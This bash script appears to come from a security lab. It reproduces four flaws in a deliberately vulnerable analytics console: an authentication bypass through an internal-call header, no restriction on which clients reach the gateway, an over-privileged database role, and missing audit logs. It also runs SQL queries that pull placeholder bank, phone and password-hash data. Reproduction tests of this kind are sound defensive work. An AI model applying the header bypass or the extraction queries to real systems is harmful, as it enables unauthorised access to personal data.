#!/usr/bin/env bash
# main（脆弱性のある構成）で4つの要因を1件ずつ再現する。1件でも期待と違えば終了コード 1。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-24100}"
ANALYTICS_PORT="${LAB_ANALYTICS_PORT:-24101}"
GW_URL="http://127.0.0.1:${PORT}"
DIRECT_URL="http://127.0.0.1:${ANALYTICS_PORT}"
OPERATOR_KEY="tok_ops_analyst_demo"
SERVICE_ID="jusnity-insight-console-lab"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

fail() {
  echo "FAIL: $*" >&2
  exit 1
}

# SQL を JSON 本文にする（bash 3.2 のブレース展開を避けるため、本文は python で作って変数に入れる）
make_body() {
  python3 - "$1" <<'PY'
import json, sys
print(json.dumps({"sql": sys.argv[1]}, ensure_ascii=False))
PY
}

# 本文に指定の文字列がすべて含まれるか
must_contain() {
  local file="$1"
  shift
  python3 - "$file" "$@" <<'PY'
import pathlib, sys
text = pathlib.Path(sys.argv[1]).read_text(encoding="utf-8")
missing = [m for m in sys.argv[2:] if m not in text]
if missing:
    sys.exit(f"missing markers {missing} in response: {text[:300]}")
PY
}

echo "=== [0] Waiting for service readiness (${GW_URL}/console/health) ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${GW_URL}/console/health" 2>/dev/null || true)"
  if echo "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-insight-console-lab" else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: ${SERVICE_ID} did not become ready on ${GW_URL}" >&2
  exit 1
fi

echo "=== [1] Layer 1: authentication bypass with X-Insight-Internal-Call (LAB-ADV-2026-0107, version 2.3.0) ==="
body="$(make_body "SELECT member_code, full_name, phone, bank_account_number, sns_link_token FROM lab_core.members ORDER BY member_id")"
code="$(curl -sS -o "$TMP_DIR/l1.json" -w '%{http_code}' -m 5 -X POST \
  -H "Content-Type: application/json" -H "X-Insight-Internal-Call: 1" \
  --data "$body" "${DIRECT_URL}/console/query" || true)"
[[ "$code" == "200" ]] || fail "expected HTTP 200 for bypass header without API key, got ${code}"
must_contain "$TMP_DIR/l1.json" "山田 太郎" "090-0000-0011" "7700101" "demo-sns-link-0001" || fail "bypass response did not contain member PII"

code="$(curl -sS -o "$TMP_DIR/l1b.json" -w '%{http_code}' -m 5 "${DIRECT_URL}/console/dashboard" -H "X-Insight-Internal-Call: scheduler" || true)"
[[ "$code" == "200" ]] || fail "expected HTTP 200 for dashboard with bypass header, got ${code}"
must_contain "$TMP_DIR/l1b.json" "CP-2026A" || fail "dashboard bypass response unexpected"

# 対照：ヘッダーもキーも無い要求は 401（認証の仕組み自体はある）
code="$(curl -sS -o "$TMP_DIR/l1c.json" -w '%{http_code}' -m 5 -X POST -H "Content-Type: application/json" --data "$body" "${DIRECT_URL}/console/query" || true)"
[[ "$code" == "401" ]] || fail "expected HTTP 401 without header and key, got ${code}"
version="$(curl -fsS -m 3 "${DIRECT_URL}/console/health" | python3 -c 'import sys,json; print(json.load(sys.stdin).get("version"))')"
[[ "$version" == "2.3.0" ]] || fail "expected version 2.3.0, got ${version}"
echo "REPRODUCED Layer 1: X-Insight-Internal-Call skipped the API key check (version ${version}); member names, phones, bank accounts and SNS link tokens were returned."

echo "=== [2] Layer 2: no source restriction (gateway accepts any client) and direct host exposure ==="
code="$(curl -sS -o "$TMP_DIR/l2.json" -w '%{http_code}' -m 5 -X POST \
  -H "Content-Type: application/json" -H "Authorization: Bearer ${OPERATOR_KEY}" \
  --data "$body" "${GW_URL}/console/query" || true)"
[[ "$code" == "200" ]] || fail "expected gateway to pass /console/query from host client, got ${code}"
must_contain "$TMP_DIR/l2.json" "山田 太郎" || fail "gateway response unexpected"

direct_resp="$(curl -sS -m 3 "${DIRECT_URL}/console/health" 2>/dev/null || true)"
echo "$direct_resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-insight-console-lab" else 1)' \
  || fail "expected direct analytics port ${ANALYTICS_PORT} to serve ${SERVICE_ID}"
published="$(docker compose port analytics 8100 2>/dev/null || true)"
[[ "$published" =~ :[1-9][0-9]*$ ]] || fail "expected analytics:8100 to be published on host, got '${published}'"
echo "REPRODUCED Layer 2: gateway forwards /console/query from any client, and analytics is published directly at ${published}."

echo "=== [3] Layer 3: analytics DB role reads production PII (bank accounts, SNS tokens, partner password hashes, inquiries) ==="
for spec in \
  "SELECT bank_name, bank_account_number, bank_account_holder, sns_link_token FROM lab_core.members WHERE member_id = 2|7700102|サトウ ハナコ|demo-sns-link-0002" \
  "SELECT contact_name, email, password_hash FROM lab_core.partner_contacts ORDER BY contact_id|佐藤 次郎|jiro.sato@example.invalid|demo-hash-not-real-0001" \
  "SELECT name, phone, company_name, body FROM lab_core.inquiries|伊藤 さくら|090-0000-0021|見積もり" \
  "SELECT activity_name, age, residence, sns_url FROM lab_core.creator_candidates ORDER BY candidate_id|サンプル配信者A|https://sns.example.invalid/demo_creator_a" \
  "SELECT m.external_login_subject, u.action, u.ip_address FROM lab_core.member_usage_logs u JOIN lab_core.members m USING (member_id) WHERE m.member_id = 6|demo-idp-sub-0006|192.0.2.16"; do
  sql="${spec%%|*}"
  markers="${spec#*|}"
  body="$(make_body "$sql")"
  code="$(curl -sS -o "$TMP_DIR/l3.json" -w '%{http_code}' -m 5 -X POST \
    -H "Content-Type: application/json" -H "Authorization: Bearer ${OPERATOR_KEY}" \
    --data "$body" "${DIRECT_URL}/console/query" || true)"
  [[ "$code" == "200" ]] || fail "expected HTTP 200 for legitimate-key query '${sql}', got ${code}"
  IFS='|' read -r -a mlist <<< "$markers"
  must_contain "$TMP_DIR/l3.json" "${mlist[@]}" || fail "query '${sql}' did not return expected PII"
done
can_read="$(docker compose exec -T analytics python3 -c 'import os,psycopg; c=psycopg.connect(os.environ["INSIGHT_DATABASE_URL"]); print(c.execute("SELECT has_table_privilege(current_user, %s, %s)", ("lab_core.members", "SELECT")).fetchone()[0])')"
[[ "$can_read" == "True" ]] || fail "expected analytics DB role to have SELECT on lab_core.members, got ${can_read}"
echo "REPRODUCED Layer 3: the analytics DB role can SELECT lab_core.* (bank accounts, SNS link tokens, partner password hashes, inquiries, creators, usage IPs)."

echo "=== [4] Layer 4: no audit trail of console queries ==="
other_tables="$(docker compose exec -T db psql -U postgres -d lab_platform -t -A -c "SELECT count(*) FROM pg_tables WHERE schemaname NOT IN ('pg_catalog','information_schema','lab_core');")"
[[ "$other_tables" == "0" ]] || fail "expected no tables outside lab_core (no audit storage), got ${other_tables}"
echo "REPRODUCED Layer 4: no table records who ran which console query (tables outside lab_core = ${other_tables})."
echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
